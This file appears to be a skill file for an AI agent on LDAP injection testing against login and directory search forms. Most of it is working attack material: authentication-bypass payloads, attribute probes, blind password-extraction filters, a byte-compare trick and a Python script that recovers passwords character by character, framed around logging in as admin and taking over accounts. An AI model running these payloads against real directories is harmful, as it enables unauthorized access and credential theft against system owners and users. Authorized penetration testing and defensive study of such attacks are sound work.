---
name: ldap-injection
description: "LDAP injection testing. Use when input builds an LDAP filter (login against AD/OpenLDAP, user/group search) — aim for auth bypass and blind attribute extraction."
metadata:
  user-invocable: "true"
---

# LDAP Injection

## Shortcut
On login/search backed by LDAP, inject filter metacharacters (`*`, `)`, `(`, `&`, `|`). Try `*` as username/password and classic always-true breakouts to bypass auth. For data, use `*)(attr=*` to confirm attributes, then boolean-blind extract passwords/attributes char-by-char with `password=X*`.

## Detection
- Submit `*` in username and password: a successful login or changed response suggests injectable filter.
- Submit `)` alone — an LDAP error / 500 hints at filter injection (then weaponize, don't rely on errors).
- False positives: a generic "invalid" for `*` could just be a non-matching value. Confirm by comparing true vs false payload responses.

## Payloads
Auth bypass / breakout:
```
*                              # wildcard user/pass
*)(uid=*))(|(uid=*             # username field
admin)(!(&(1=0                 # username; pass = q))
' or '1'='1    ' or ''='       # when quoted
```
Attribute probes:
```
*)(userPassword=*       *)(cn=*       *)(mail=*       *)(objectClass=*
```
Blind extraction (wildcard suffix, extend on OK):
```
(&(sn=admin)(password=*))      -> OK (has password)
(&(sn=admin)(password=M*))     -> OK (starts with M)
(&(sn=admin)(password=MY*))    -> OK ...
```
userPassword byte-compare via ordering rule:
```
userPassword:2.5.13.18:=\xx          # one byte at a time
```

## Bypasses
- Both fields injectable -> use one for the wildcard and the other to close/open parens so the filter stays valid.
- Char-set limited field -> `codepoints-to-string` / byte-wise `2.5.13.18` matching for octet strings.

## Escalation & Impact
- Auth bypass -> log in as admin. Blind extraction -> recover password hashes/attributes of arbitrary users -> ATO.
- Demonstrate by extracting one sensitive attribute or logging in without valid creds.

## Payload script (blind)
```python
import requests, string
alpha = string.ascii_letters + string.digits
flag = ""
while True:
    for c in alpha:
        r = requests.get(f"http://t?search=admin*)(password={flag}{c}")
        if "TRUE" in r.text: flag += c; print(flag); break
    else: break
```

## Tools
- [xcat](https://github.com/orf/xcat) (XPath cousin), manual Burp Intruder for blind extraction.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/LDAP%20Injection
- https://owasp.org/www-community/attacks/LDAP_Injection
